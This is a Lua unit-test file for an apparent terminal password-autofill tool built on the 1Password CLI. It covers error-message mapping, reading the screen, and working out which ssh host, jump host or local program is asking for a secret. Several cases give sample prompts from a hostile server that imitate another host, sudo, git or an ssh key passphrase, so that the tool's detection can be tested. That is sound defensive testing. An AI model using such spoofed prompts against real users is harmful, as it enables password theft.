  check("op_error hides stdout", (msg .. tostring(hint)):find("SECRET", 1, true), nil)
  check("op_error message", msg, "1Password CLI failed")
  check("op_error first line as the hint", hint, "[ERROR] boom")
  check("op_error timeout", (M.op_error({ timed_out = true, stderr = "" })), "1Password did not answer in time")
  check("op_error out of time", (M.op_error({ timed_out = true, out_of_time = true, stderr = "" })), "That took too long")
  check("op_error dismissed", (M.op_error({ ok = false, stderr = "[ERROR] authorization prompt dismissed, please try again" })),
    "1Password approval was cancelled")
  check("op_error approval timeout", (M.op_error({ ok = false, stderr = "[ERROR] authorization timeout" })),
    "1Password approval was not given in time")
  check("op_error not connected", (M.op_error({ ok = false, stderr =
    "[ERROR] connecting to desktop app: read: connection reset, make sure the CLI integration is enabled" })),
    "1Password CLI is not connected")
  check("op_error no accounts", (M.op_error({ ok = false, stderr = "[ERROR] No accounts configured for use with 1Password CLI." })),
    "1Password CLI is not connected")
  check("op_error could not run", (M.op_error(nil, "no such file")), "Could not run the 1Password CLI")
  check("op_error locked", (M.op_error({ ok = false, stderr = "[ERROR] 1Password is locked" })), "1Password CLI is not connected")
  check("op_error not signed in", (M.op_error({ ok = false, stderr =
    "[ERROR] You are not currently signed in. Please run `op signin --help` for instructions" })), "1Password CLI is not connected")
  check("op_error denied", (M.op_error({ ok = false, stderr = "[ERROR] authorization denied" })), "1Password approval was cancelled")
  check("op_error about a field quotes the item's name, which is not read for other words",
    (M.op_error({ ok = false, stderr = "[ERROR] 'password' isn't a field in the \"door (locked, cancelled)\" item" })),
    "1Password CLI failed")

  -- what op says about accounts, vaults and a slow approval (the texts of op 2.43)
  local function said(stderr)
    local message, hint = M.op_error({ ok = false, code = 1, stdout = "", stderr = "[ERROR] 2026/12/10 17:00:00 " .. stderr })
    return message .. " / " .. tostring(hint)
  end
  check("op_error two accounts and none chosen",
    said("multiple accounts found. Use the --account flag or set the OP_ACCOUNT environment variable to select an account."),
    "1Password has more than one account / Set the account option of op_fill to the sign-in address or ID of the one to use.")
  for _, text in ipairs({ 'found no accounts for filter "acme"', "no account found for filter acme",
                          "The account details you entered aren't saved on this device. Use `op signin` to sign in to an account." }) do
    check("op_error the account option names no account [" .. text:sub(1, 28) .. "]", said(text),
      "1Password has no account by that name / Check the account option of op_fill.")
  end
  for _, text in ipairs({ 'found multiple accounts for filter "example"', "Multiple accounts found matching the given filter.",
                          'More than one account on this device matches "example". Use the account\'s shorthand instead.' }) do
    check("op_error the account option fits several [" .. text:sub(1, 28) .. "]", said(text),
      "More than one 1Password account fits the account option / Set the account option of op_fill to the ID of the one to use.")
  end
  check("op_error an approval that took too long", said("authorization took too long, please try again"),
    "1Password approval was not given in time / Press the key again.")
  check("op_error about a vault quotes the vault's name, which is not read for other words",
    said('"unlock (cancelled)" isn\'t a vault in this account. Specify the vault with its ID or name.'),
    '1Password CLI failed / [ERROR] 2026/12/10 17:00:00 "unlock (cancelled)" isn\'t a vault in this account. Specify the vault with its ID or name.')
  check("op_error about an item quotes the item's name, which is not read for other words",
    said('"door (locked, denied)" isn\'t an item in the "Private" vault. Specify the item with its UUID, name, or domain.'),
    '1Password CLI failed / [ERROR] 2026/12/10 17:00:00 "door (locked, denied)" isn\'t an item in the "Private" vault. Specify the item with its UUID, name, or domain.')
  -- op sees no account at all: the 1Password setting, and in a second row the macOS setting
  local message, hint, more = M.op_error({ ok = false, stderr = "[ERROR] 2026/12/10 17:00:00 No accounts configured for use with 1Password CLI." })
  check("op_error no accounts: the hint names the 1Password setting", hint,
    'In 1Password: Settings > Developer > turn on "Integrate with 1Password CLI".')
  check("op_error no accounts: a second row names the macOS setting", type(more) == "table" and more[1],
    "If it is on, check System Settings > Privacy & Security > Files & Folders")
  check("op_error no accounts: and what to do there", type(more) == "table" and more[2],
    'Turn on "Data shared by 1Password" for Rex there, then restart Rex.')
  message, hint, more = M.op_error({ ok = false, stderr = "[ERROR] 2026/12/10 17:00:00 connecting to desktop app: read: connection reset" })
  check("op_error the app does not answer: the hint as before", hint,
    "Unlock 1Password. In its Settings > Developer, turn on \"Integrate with 1Password CLI\".")
  check("op_error the app does not answer: no second row", more, nil)
end

-- A stand-in terminal ------------------------------------------------------------------------
-- format and blob_read count max_bytes the way the Rex 1.0.1 server does: on the JSON form of
-- the text, where a line break costs 2 bytes and < > & cost 6.
local function json_cost(ch)
  local b = ch:byte()
  if ch == "\n" or ch == "\t" or ch == "\r" or ch == '"' or ch == "\\" or b == 8 or b == 12 then return 2 end
  if b < 32 or ch == "<" or ch == ">" or ch == "&" then return 6 end
  return 1
end
local function json_prefix(s, budget)
  local used = 0
  for i = 1, #s do
    used = used + json_cost(s:sub(i, i))
    if used > budget then return s:sub(1, i - 1) end
  end
  return s
end

local SECRETS = { srv1aaaaaaaaaaaaaaaaaaaaaa = "S3cr3t-prod-db!", gh1aaaaaaaaaaaaaaaaaaaaaaa = "gh-login-pw",
                  mac1aaaaaaaaaaaaaaaaaaaaaa = "mac-login-pw", db1aaaaaaaaaaaaaaaaaaaaaaa = "pg-app-rw-pw",
                  jmp1aaaaaaaaaaaaaaaaaaaaaa = "jump-pw", tgt1aaaaaaaaaaaaaaaaaaaaaa = "target-pw",
                  key1aaaaaaaaaaaaaaaaaaaaaa = "key-pass-123", root1aaaaaaaaaaaaaaaaaaaaa = "root-pw" }
local function ran(stdout) return { ok = true, code = 0, stdout = stdout, stderr = "" } end
local function broke(stderr) return { ok = false, code = 1, stdout = "", stderr = stderr } end

-- A stand-in for op. usernames: item id -> username field, for items that are not logins.
local function fake_op(items_json, usernames)
  return function(argv)
    local a = table.concat(argv, " ", 2)
    if a:find("^item list") then return ran(items_json) end
    if a:find("^read") then
      local id, field = a:match("op://[^/]+/([^/]+)/(%w+)")
      if field == "password" and SECRETS[id] then return ran(SECRETS[id]) end
      if field == "username" and usernames and usernames[id] then return ran(usernames[id]) end
      return broke("[ERROR] could not read secret: '" .. tostring(field) .. "' isn't a field in the \"x\" item")
    end
    if a:find("^item get") and a:find("--otp", 1, true) then
      if a:find("gh1a", 1, true) then return ran("123456\n") end
      return broke('[ERROR] 2026/12/10 17:00:00 item "x" doesn\'t contain any OTP-type fields')
    end
    if a:find("^signout") then return ran("") end
    return broke("[ERROR] unexpected: " .. a)
  end
end

-- w describes the pane: mode, fg, ancestors, text, ps, job, reading, sshg, op, choose. The returned
-- env logs into w.writes, w.execs and w.picks, and into w.events in the order things happened.
local function world(w)
  w.writes, w.execs, w.picks, w.events = {}, {}, {}, {}
  -- A check on a list that was never shown fails with "got nil" instead of stopping the run.
  local no_rows = setmetatable({}, { __index = function() return {} end })
  setmetatable(w.picks, { __index = function() return { items = no_rows } end })
  w.mode = w.mode or { echo = false, canonical = true, signals = true }
  local env = {}
  -- The processes of the job besides the program in front. An entry of w.job is a command line
  -- (its pid is then the pid in front plus its place in the list) or { pid = N, args = "..." }.
  local function others()
    local pid = w.fg and w.fg.pid or 0
    local out = {}
    for i, extra in ipairs(w.job or {}) do
      out[#out + 1] = type(extra) == "table" and extra or { pid = pid + i, args = extra }
    end
    return out
  end
  function env.call(creator, method, args)
    w.events[#w.events + 1] = "call " .. method
    if w.on_call then w.on_call(method, args) end
    if w.dead then return nil, "block is not a terminal" end
    if method == "input_mode" then return w.mode end
    if method == "process" then return { foreground = w.fg, ancestors = w.ancestors or {} } end
    if method == "format" then
      local text = w.text or ""
      local first = json_prefix(text, args.max_bytes or 49152)
      if #first < #text then return { content = first, id = "blob1", total = #text } end
      return { content = first }
    end
    if method == "blob_read" then
      local text = w.text or ""
      local chunk = text:sub(args.offset + 1, args.offset + math.max(args.max_bytes, 4))
      local data = json_prefix(chunk, args.max_bytes)
      return { data = data, total = #text, eof = (args.offset + #chunk >= #text) and #data == #chunk }
    end
    if method == "write" then
      if w.write_fails then return nil, "block is closed" end
      w.writes[#w.writes + 1] = args.data
      return true
    end
    return nil, "unknown method"
  end
  function env.exec(argv, opts)
    w.execs[#w.execs + 1] = table.concat(argv, " ")
    w.events[#w.events + 1] = "exec " .. table.concat(argv, " ")
    w.last_opts = opts
    if w.on_exec then w.on_exec(argv, opts) end
    if argv[1] == "/bin/ps" then
      -- "-p PID" answers with the process group of the program in front, the group in front on its
      -- terminal, and its command line; "-g GROUP" lists the whole job as pid, parent, state and
      -- command line. w.job holds the other processes (children of the one in front unless they
      -- say otherwise). w.tpgid and w.inner describe a shell on a terminal of its own (script,
      -- sudo -s): the group in front there, and its processes.
      local pid = w.fg and w.fg.pid or 0
      local group = w.pgid or pid
      if argv[4] == "-p" then
        return ran(string.format("%5d %5d %s\n", group, w.tpgid or group, w.ps or ""))
      end
      if w.ps_fails then return broke("") end
      local lines = {}
      local function line(p, parent)
        lines[#lines + 1] = string.format("%5d %5d %-4s %s", p.pid, p.ppid or parent, p.stat or "S+", p.args)
      end
      if w.tpgid and w.tpgid ~= group and argv[5] == tostring(w.tpgid) then
        for _, p in ipairs(w.inner or {}) do line(p, pid) end
        return ran(table.concat(lines, "\n") .. "\n")
      end
      local leads = w.pgid and w.pgid ~= pid
      if leads then line({ pid = w.pgid, args = w.leader or "leader" }, 90) end
      line({ pid = pid, ppid = w.ppid, stat = w.stat, args = w.ps or "" }, leads and w.pgid or 90)
      for _, p in ipairs(others()) do line(p, pid) end
      return ran(table.concat(lines, "\n") .. "\n")
    end
    if argv[1] == "/usr/sbin/lsof" then
      -- What lsof prints for the listed processes: for each one it can look into, its working
      -- folder, its input (fd 0) and, when it has the terminal open under its own name, /dev/tty.
      --   w.reading   who has /dev/tty, by place in the job (1 is the program in front, 0 the
      --               leader of its group when that is another process); false for nobody. By
      --               default the first ssh-family program of the job, or the one in front.
      --   w.unseen    places lsof can't look into (processes of root); true for all of them
      --   w.stdin     place -> what the input is ("/dev/null", "->0x1" for a pipe), or one
      --               such name for every process but the one in front. By default a terminal,
      --               and a pipe for the "ssh -W" that carries a connection for another ssh.
      -- An entry of w.job or w.inner can say the same for itself: holds, unseen, stdin.
      -- w.lsof = false: lsof could not be run.
      if w.lsof == false then return nil, "no such file or directory" end
      local pid = w.fg and w.fg.pid or 0
      local function name_of(args)
        local first = (args or ""):match("^(%S+)") or ""
        return ((first:match("([^/]+)$") or ""):gsub("^%((.*)%)$", "%1"):gsub("^%-", "")):lower()
      end
      local family = { ssh = true, scp = true, sftp = true, slogin = true, mosh = true, autossh = true,
                       ["ssh-copy-id"] = true, rsync = true }
      local procs, by_place = {}, {}
      local function add(place, p, name)
        p.place, p.name = place, name or name_of(p.args)
        procs[p.pid] = p
        by_place[place] = p
      end
      if w.tpgid and w.tpgid ~= (w.pgid or pid) then
        for i, p in ipairs(w.inner or {}) do add(i, p) end
      else
        if w.pgid and w.pgid ~= pid then add(0, { pid = w.pgid, args = w.leader or "leader" }) end
        add(1, { pid = pid, args = w.ps or "" }, w.fg and (w.fg.name or ""):lower())
        for i, p in ipairs(others()) do add(i + 1, p) end
      end
      local explicit = w.reading ~= nil
      for _, p in pairs(procs) do
        if p.holds ~= nil then explicit = true end
      end
      local reading = {}
      if not explicit then
        local first = nil
        for place = 0, #by_place do
          local p = by_place[place]
          if p and family[p.name] and not first then first = p end
        end
        first = first or by_place[1]
        if first then reading[first.pid] = true end
      elseif w.reading then
        for _, place in ipairs(type(w.reading) == "table" and w.reading or { w.reading }) do
          if by_place[place] then reading[by_place[place].pid] = true end
        end
      end
      local unseen = {}
      for _, place in ipairs(type(w.unseen) == "table" and w.unseen or {}) do
        if by_place[place] then unseen[by_place[place].pid] = true end
      end
      local out = {}
      for listed in argv[4]:gmatch("%d+") do
        local p = procs[tonumber(listed)]
        if p and w.unseen ~= true and not unseen[p.pid] and not p.unseen then
          local input = p.stdin
          if not input and type(w.stdin) == "table" then input = w.stdin[p.place] end
          if not input and type(w.stdin) == "string" and p.place ~= 1 then input = w.stdin end
          if not input and family[p.name] and (" " .. p.args .. " "):find(" -W ", 1, true) then input = "->0x1" end
          out[#out + 1] = "p" .. p.pid .. "\nfcwd\nn/Users/tester\nf0\nn" .. (input or "/dev/ttys003")
          if reading[p.pid] or p.holds then out[#out + 1] = "f3\nn/dev/tty" end
        end
      end
      if #out == 0 then return broke("") end
      return ran(table.concat(out, "\n") .. "\n")
    end
    if argv[1] == "/usr/bin/ssh" then
      if w.sshg == false then return broke("") end
      local answer = w.sshg
      if type(answer) == "table" then answer = answer[argv[#argv]] end
      return ran(answer or ("host " .. argv[#argv] .. "\nhostname " .. argv[#argv] .. "\n"))
    end
    w.op_opts = opts
    return w.op(argv, opts)
  end
  function env.pick(request)
    w.picks[#w.picks + 1] = request
    return w.choose(request, #w.picks)
  end
  env.now = w.now
  return env
end

local function first_row(request) return request.items[1].id end
local function titled(title)
  return function(request)
    for _, item in ipairs(request.items) do
      if item.title == title then return item.id end
    end
    return nil, "cancelled"
  end
end
local function labels(request)
  local out = {}
  for _, item in ipairs(request.items) do out[#out + 1] = item.detail or "-" end
  return table.concat(out, ",")
end
local function op_calls(w)
  local n = 0
  for _, line in ipairs(w.execs) do
    if line:find("fake-op", 1, true) then n = n + 1 end
  end
  return n
end
local function read_file(path)
  local f = io.open(path, "r")
  if not f then return "" end
  local text = f:read("*a")
  f:close()
  return text
end

local STATE = root .. "/test/state.unit.tmp.json"
local function reset(options)
  M.options.op = root .. "/test/fake-op"
  M.options.state_file = STATE
  M.options.remember = true
  M.options.press_enter = true
  M.options.lock_after_fill = true
  M.options.allow_cli = false
  M.options.categories = "Login,Password,Server,Database"
  M.options.tag, M.options.vault, M.options.account, M.options.op_env = nil, nil, nil, nil
  for k, v in pairs(options or {}) do M.options[k] = v end
  os.remove(STATE)
  M.last_fill = {}
  M.via_app = false
end
local ctx = { block_id = "block:test", origin = "key" }
local HIDDEN = { echo = false, canonical = true, signals = true }
local RAW = { echo = false, canonical = false, signals = false }
local ECHO = { echo = true, canonical = true, signals = true }

-- last_line ----------------------------------------------------------------------------------
do
  local w = { text = "total 3\nfile-a\nfile-b\n[sudo] password for deploy: " }
  local line, above = M.last_line(world(w), "b")
  check("last_line short pane", line, "[sudo] password for deploy:")
  check("last_line line above", above, "file-b")
  local _, _, short_tail, short_above = M.last_line(world({ text = "one\ntwo  \n\nthree: \n\n" }), "b")
  check("last_line: the end of the screen stops at the last text", short_tail, "one\ntwo  \n\nthree:")
  check("last_line: and the screen above the last line", short_above, "one\ntwo")
  _, _, short_tail, short_above = M.last_line(world({ text = "Password: " }), "b")
  check("last_line: one line has nothing above it", short_above, "")

  -- a used pane: far more than fits in one reply, with characters that cost extra as JSON
  local rows = {}
  for i = 1, 400 do rows[#rows + 1] = "-rw-r--r--  1 deploy  staff  " .. i .. " Dec 10 17:00 <file & \"name\" " .. i .. ">" end
  local long = table.concat(rows, "\n")
  w = { text = long .. "\nSorry, try again.\n[sudo] password for deploy: " }
  local tail
  line, above, tail = M.last_line(world(w), "b")
  check("last_line used pane", line, "[sudo] password for deploy:")
  check("last_line used pane, line above", above, "Sorry, try again.")
  check("last_line tail ends at the prompt", tail:sub(-27), "[sudo] password for deploy:")
  w = { text = long .. "\n" .. string.rep("x", 5000) .. "\nPassword: " }
  check("last_line after a very long line", (M.last_line(world(w), "b")), "Password:")
  -- every size around the point where one reply stops being enough
  local wrong = 0
  for n = 1, 120 do
    local parts = {}
    for i = 1, n do parts[#parts + 1] = "drwxr-xr-x  5 deploy  staff  160 Dec 10 17:0" .. (i % 10) .. " dir" .. i end
    w = { text = table.concat(parts, "\n") .. "\ndeploy@prod-db.example.com's password: " }
    if (M.last_line(world(w), "b")) ~= "deploy@prod-db.example.com's password:" then wrong = wrong + 1 end
  end
  check("last_line right at every pane size", wrong, 0)
  -- a reply that stops short of the end is not trusted
  local env = world({ text = long .. "\nPassword: " })
  local real = env.call
  env.call = function(creator, method, args)
    local r = real(creator, method, args)
    if method == "blob_read" then r.eof = false end
    return r
  end
  check("last_line without the end of the screen is unknown", (M.last_line(env, "b")), nil)
  check("last_line on a block that is not a terminal", (M.last_line(world({ dead = true }), "b")), nil)
end

-- context ------------------------------------------------------------------------------------
do
  local function context_of(w, c)
    local env = world(w)
    local snap = M.snapshot(env, "b")
    return M.context(env, snap, c or {}), snap
  end

  local c = context_of({ mode = HIDDEN, fg = { name = "sudo", pid = 9 }, ancestors = { { name = "zsh", user = "me" } },
                         text = "Password:" })
  check("context sudo: service", c.service, "sudo")
  check("context sudo: the user who ran it", c.user, "me")
  check("context sudo: this machine", c.host, "this-mac")
  check("context sudo: the prompt named nobody", c.named, false)
  check("context sudo: no doubt", c.doubt, nil)

  c = context_of({ mode = HIDDEN, fg = { name = "su", pid = 9 }, ps = "su - postgres", text = "Password:" })
  check("context su: user", c.user, "postgres")
  check("context su: host", c.host, "this-mac")
  check("context su: service", c.service, "su")

  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh -p 2222 deploy@prod-db",
              sshg = "host prod-db\nuser deploy\nhostname prod-db.example.com\nport 2222\n",
              text = "deploy@prod-db's password: " }
  c = context_of(w)
  check("context ssh alias: the real host", c.host, "prod-db.example.com")
  check("context ssh alias: the typed name", c.alias, "prod-db")
  check("context ssh alias: user", c.user, "deploy")
  check("context ssh alias: no conflict", c.conflict, nil)
  check("context ssh alias: no doubt", c.doubt, nil)
  check("context ssh alias: Rex stands behind the host", c.vouched, true)
  check("context ssh alias: the job was looked at for who has the terminal", w.execs[3], "/usr/sbin/lsof -a -p 9 -d ^txt -Fpfn")
  check("context ssh alias: ssh -G was asked with --", w.execs[4], "/usr/bin/ssh -G -l deploy -p 2222 -- prod-db")
  check("context ssh alias: the ones that can get the answer", c.standing, "9|||")
  check("context ssh alias: the job is known by its processes", c.job_key, "9")
  w.text = "deploy@prod-db.example.com's password: "
  check("context ssh alias: the resolved name in the prompt is this ssh's too", context_of(w).conflict, nil)

  -- the names ssh uses for its host in its own prompts: HostName and HostKeyAlias count
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh -o HostKeyAlias=db-alias deploy@10.1.2.3",
                   text = "deploy@db-alias's password: " })
  check("context HostKeyAlias: no conflict", c.conflict, nil)
  check("context HostKeyAlias: the host is where ssh goes", c.host, "10.1.2.3")
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh -o HostName=10.9.8.7 deploy@nick",
                   text = "deploy@10.9.8.7's password: " })
  check("context -o HostName: no conflict", c.conflict, nil)
  check("context -o HostName: host", c.host, "10.9.8.7")
  check("context -o HostName: the typed name", c.alias, "nick")
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh deploy@2001:db8::1",
                   text = "deploy@2001:db8::1's password: " })
  check("context IPv6 address: no conflict", c.conflict, nil)
  check("context IPv6 address: host", c.host, "2001:db8::1")

  -- inside the session: a remote sudo prompt belongs to the host ssh went to
  c = context_of({ mode = RAW, fg = { name = "ssh", pid = 9 }, ps = "ssh deploy@prod-db.example.com",
                   text = "[sudo] password for deploy: " })
  check("context remote sudo: host from the command line", c.host, "prod-db.example.com")
  check("context remote sudo: service from the prompt", c.service, "sudo")
  check("context remote sudo: no conflict", c.conflict, nil)
  check("context remote sudo: no doubt", c.doubt, nil)
  check("context remote sudo: named by the prompt", c.named, true)

  c = context_of({ mode = RAW, fg = { name = "ssh", pid = 9 }, ps = "ssh deploy@bastion.example.com", text = "Password: " })
  check("context bare prompt inside ssh: not named", c.named, false)
  check("context bare prompt inside ssh: service is the program in front", c.service, "ssh")

  -- ssh typed inside the session: the prompt names a machine this ssh was not started for
  c = context_of({ mode = RAW, fg = { name = "ssh", pid = 9 }, ps = "ssh deploy@bastion.example.com",
                   text = "deploy@db7.internal's password: " })
  check("context nested ssh: flagged", c.conflict, "This ssh goes to bastion.example.com, but the prompt names db7.internal")
  check("context nested ssh: matched on the prompt's host", c.host, "db7.internal")
  check("context nested ssh: the outer host is not mixed in", c.alias, nil)
  check("context nested ssh: the real destination is kept", c.dest, "bastion.example.com")

  -- a hostile server words its keyboard-interactive prompt like another host's
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh shared-dev.example.net",
                   text = "(me@shared-dev.example.net) deploy@prod-db.example.com's password: " })
  check("context spoofed host: flagged", c.conflict,
    "This ssh goes to shared-dev.example.net, but the prompt names prod-db.example.com")
  check("context spoofed host: the host is the one ssh named", c.host, "shared-dev.example.net")
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh shared-dev.example.net",
                   text = "(me@shared-dev.example.net)\ndeploy@prod-db.example.com's password: " })
  check("context spoofed host on its own line: flagged", c.conflict ~= nil, true)
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh shared-dev.example.net",
                   text = "[sudo] password for me: " })
  check("context spoofed service: flagged", c.conflict, "This ssh is asking, but the prompt reads like sudo")
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh shared-dev.example.net",
                   text = "Password for 'https://octo@github.com': " })
  check("context spoofed git prompt: flagged", c.conflict ~= nil, true)
  -- the honest forms of the same server's prompts
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh shared-dev.example.net",
                   text = "(me@shared-dev.example.net) Passwort: " })
  check("context a server's own wording: no conflict", c.conflict, nil)
  check("context a server's own wording: host", c.host, "shared-dev.example.net")
  check("context a server's own wording: user", c.user, "me")
  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh shared-dev.example.net",
                   text = "(me@shared-dev.example.net) Duo two-factor login for me\nPasscode or option (1-1): " })
  check("context second line of a server's prompt: kind", c.kind, "otp")
  check("context second line of a server's prompt: it is this ssh's question", c.host, "shared-dev.example.net")
  check("context second line of a server's prompt: no conflict", c.conflict, nil)

  -- A jump host. Two ssh processes make up the job: the one in front goes to the target, the
  -- one it started carries the connection through the jump host. Whichever is reading the
  -- terminal is the one asking. The prompt only claims a name.
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 60 }, ps = "ssh -J ops@jump.example.com deploy@target.internal",
        job = { "/usr/bin/ssh -l ops -W [target.internal]:22 jump.example.com" },
        text = "ops@jump.example.com's password: ", reading = 2 }
  c = context_of(w)
  check("context jump hop is reading: no conflict", c.conflict, nil)
  check("context jump hop is reading: no doubt", c.doubt, nil)
  check("context jump hop is reading: host", c.host, "jump.example.com")
  check("context jump hop is reading: user", c.user, "ops")
  check("context jump hop is reading: the target is not mixed in", c.dest, "jump.example.com")
  check("context jump: both ssh were looked at", w.execs[3], "/usr/sbin/lsof -a -p 60,61 -d ^txt -Fpfn")
  check("context jump: the hop is the one that can get the answer", c.standing, "61||60|")
  check("context jump: the job is known by its processes", c.job_key, "60,61")
  w.reading = 1
  c = context_of(w)
  check("context the target is reading, the prompt names the jump host: flagged", c.conflict,
    "This ssh goes to target.internal, but the prompt names jump.example.com")
  check("context the target is reading: the real destination is kept", c.dest, "target.internal")
  check("context the target is reading: the jump host is not vouched for", c.vouched, nil)
  w.text = "deploy@target.internal's password: "
  c = context_of(w)
  check("context jump target: no conflict", c.conflict, nil)
  check("context jump target: host", c.host, "target.internal")
  w.reading = 2
  check("context the hop is reading, the prompt names the target: flagged", context_of(w).conflict,
    "The ssh that is asking goes to jump.example.com, but the prompt names target.internal")
  w.text, w.reading = "deploy@elsewhere.example's password: ", 1
  check("context jump, a third host: flagged", context_of(w).conflict,
    "This ssh goes to target.internal, but the prompt names elsewhere.example")
  -- a prompt that names nobody is the question of whichever ssh is reading
  w.text, w.reading = "(ops@jump.example.com) Duo two-factor login for ops\nPasscode or option (1-1): ", 2
  c = context_of(w)
  check("context jump, unnamed line, the hop is reading: host", c.host, "jump.example.com")
  check("context jump, unnamed line, the hop is reading: user", c.user, "ops")
  w.reading = 1
  check("context jump, unnamed line, the target is reading: host", context_of(w).host, "target.internal")
  w.text, w.reading = "(ops@jump.example.com) Verification code: ", 2
  c = context_of(w)
  check("context jump, a code for the hop: kind", c.kind, "otp")
  check("context jump, a code for the hop: host", c.host, "jump.example.com")
  check("context jump, a code for the hop: no conflict", c.conflict, nil)
  -- nobody has the terminal open: the line goes to the input of the ssh in front (the hop's input
  -- is a pipe), so a prompt that names the jump host does not fit it
  w.text, w.reading = "ops@jump.example.com's password: ", false
  c = context_of(w)
  check("context jump, nobody holds the terminal: flagged", c.conflict,
    "This ssh goes to target.internal, but the prompt names jump.example.com")
  check("context jump, nobody holds the terminal: not vouched", c.vouched, nil)
  check("context jump, nobody holds the terminal: the ssh in front can get the answer", c.standing, "||60|")
  -- both seen holding it, or no look possible: Rex can't tell, and says so instead of guessing
  w.reading = { 1, 2 }
  check("context jump, two readers seen: doubt", context_of(w).doubt,
    "Rex can't tell which host is asking: target.internal or jump.example.com")
  w.reading, w.lsof = nil, false
  check("context jump, lsof can't run: doubt", context_of(w).doubt,
    "Rex can't tell which host is asking: target.internal or jump.example.com")
  w.lsof = nil
  w.text, w.reading = "deploy@elsewhere.example's password: ", false
  check("context jump, no reader seen, a third host: flagged", context_of(w).conflict,
    "This ssh goes to target.internal, but the prompt names elsewhere.example")
  w.text = "Password: "
  c = context_of(w)
  check("context jump, nobody holds the terminal, bare prompt: the host of the ssh in front", c.host, "target.internal")
  check("context jump, nobody holds the terminal, bare prompt: no doubt", c.doubt, nil)
  w.reading = { 1, 2 }
  c = context_of(w)
  check("context jump, two readers seen, bare prompt: no host", c.host, nil)
  check("context jump, two readers seen, bare prompt: doubt", c.doubt ~= nil, true)
  -- inside the session every key goes to the ssh in front
  w.mode, w.reading, w.text = RAW, nil, "ops@jump.example.com's password: "
  check("context jump, inside the session, the prompt names the jump host: flagged", context_of(w).conflict,
    "This ssh goes to target.internal, but the prompt names jump.example.com")
  w.text = "[sudo] password for deploy: "
  check("context jump, inside the session: a sudo prompt is the target's", context_of(w).host, "target.internal")
  w.mode = HIDDEN
  -- the jump host from the ssh settings file: the hop is still a process of its own
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh target",
        job = { "/usr/bin/ssh -l ops -W [target.internal]:22 bastion2.example.com" },
        sshg = { target = "host target\nhostname target.internal\nproxyjump ops@bastion2.example.com\n" },
        text = "ops@bastion2.example.com's password: ", reading = 2 }
  c = context_of(w)
  check("context jump host from ssh config: no conflict", c.conflict, nil)
  check("context jump host from ssh config: host", c.host, "bastion2.example.com")
  w.reading = 1
  check("context jump host from ssh config, the target is reading: flagged", context_of(w).conflict,
    "This ssh goes to target.internal, but the prompt names bastion2.example.com")

  -- two ssh to the same place (a tunnel and a session): the answer can only go there
  w = { mode = HIDDEN, fg = { name = "bash", pid = 30 }, ps = "bash ./tunnel.sh",
        job = { "ssh -N -L 5432:localhost:5432 deploy@prod-db.example.com", "ssh deploy@prod-db.example.com uptime" },
        text = "deploy@prod-db.example.com's password: ", reading = false }
  c = context_of(w)
  check("context two ssh to one host, no reader seen: no doubt", c.doubt, nil)
  check("context two ssh to one host, no reader seen: host", c.host, "prod-db.example.com")
  check("context two ssh to one host, no reader seen: vouched", c.vouched, true)
  w.text = "Password: "
  check("context two ssh to one host under a script, bare prompt: no host is guessed", context_of(w).host, nil)

  -- many ssh at once: the one that is reading is found although only a few are read up front
  w = { mode = HIDDEN, fg = { name = "xargs", pid = 100 }, ps = "xargs -P 8 -I{} ssh {} uptime",
        job = { "ssh web1.example.com uptime", "ssh web2.example.com uptime", "ssh web3.example.com uptime",
                "ssh web4.example.com uptime", "ssh web5.example.com uptime", "ssh web6.example.com uptime" },
        text = "me@web6.example.com's password: ", reading = 7, stdin = "/dev/null" }
  c = context_of(w)
  check("context many ssh, the sixth is reading: host", c.host, "web6.example.com")
  check("context many ssh, the sixth is reading: no conflict", c.conflict, nil)
  check("context many ssh, the sixth is reading: no doubt", c.doubt, nil)
  w.text = "me@web2.example.com's password: "
  check("context many ssh, the sixth is reading, the prompt names the second: flagged", context_of(w).conflict,
    "The ssh that xargs started goes to web6.example.com, but the prompt names web2.example.com")

  -- key passphrases belong to the key file. ssh asks for them itself, but a server can make
  -- ssh show the same words, so the item is never marked: c.doubt says why.
  local home = os.getenv("HOME") or ""
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh deploy@alpha.example.com",
        sshg = "hostname alpha.example.com\nidentityfile ~/.ssh/id_ed25519\n",
        text = "Enter passphrase for key '" .. home .. "/.ssh/id_ed25519': " }
  c = context_of(w)
  check("context key passphrase: no conflict for this ssh's own key", c.conflict, nil)
  check("context key passphrase: doubt", c.doubt, "Check who requested the key passphrase. It could be ssh or alpha.example.com")
  check("context key passphrase: named after the key", c.host, "id_ed25519")
  check("context key passphrase: the ssh user is not mixed in", c.user, nil)
  check("context key passphrase: the ssh host is not mixed in", c.alias, nil)
  check("context key passphrase: title", M.title("password", c, false), "Type passphrase for the ssh key id_ed25519")
  w.text = "Enter passphrase for key '/somewhere/else/id_rsa': "
  check("context key passphrase for another key: flagged", context_of(w).conflict,
    "The prompt names a key file this ssh was not started with")
  w.text = "Enter passphrase for key '" .. home .. "/.ssh/id_ed25519': "
  w.mode = RAW
  check("context key passphrase from the far side: flagged", context_of(w).conflict ~= nil, true)
  w.mode, w.ps = HIDDEN, "ssh -o IdentityFile=~/.ssh/id_ed25519 deploy@alpha.example.com"
  w.sshg = "hostname alpha.example.com\n"
  check("context key passphrase, the key given with ~/: this ssh's own key", context_of(w).conflict, nil)

  -- ssh shows only the first 100 bytes of a long key path
  local deep = "/Volumes/work/" .. string.rep("customer-keys/", 6) .. "deploy_ed25519"
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh -i " .. deep .. " deploy@alpha.example.com",
        text = "Enter passphrase for key '" .. deep:sub(1, 100) .. "': " }
  c = context_of(w)
